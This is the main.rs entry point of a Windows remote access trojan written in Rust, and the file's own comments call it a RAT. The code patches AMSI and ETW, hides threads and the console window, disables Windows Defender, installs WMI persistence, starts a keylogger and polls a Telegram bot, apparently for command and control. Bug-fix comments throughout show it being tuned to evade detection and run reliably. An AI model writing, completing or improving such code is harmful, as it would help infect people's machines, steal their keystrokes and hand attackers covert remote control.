#![windows_subsystem = "windows"]   // BUGFIX #6: no console flash
// language: Rust 1.78+, file: src/main.rs, target: x86_64-pc-windows-msvc
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

fn main() {
    // BUGFIX #7: removed the "if path contains 'Windows Defender' then self-delete"
    // block — it killed the RAT on launch because loader drops it there.

    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
    }

    features::persist::disable_defender();          // BUGFIX #12: now admin-aware
    features::persist::setup_wmi_persistence();     // BUGFIX #11: now admin-aware + safe quoting

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if !hwnd.is_invalid() {                     // BUGFIX #19: was `hwnd.0 != 0`
            let _ = ShowWindow(hwnd, SW_HIDE);
        }
    }

    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl);   // BUGFIX #16: lower CPU

    thread::spawn(|| {
        telegram::poll_bot();
    });

    loop {
        thread::sleep(Duration::from_secs(60));
    }
}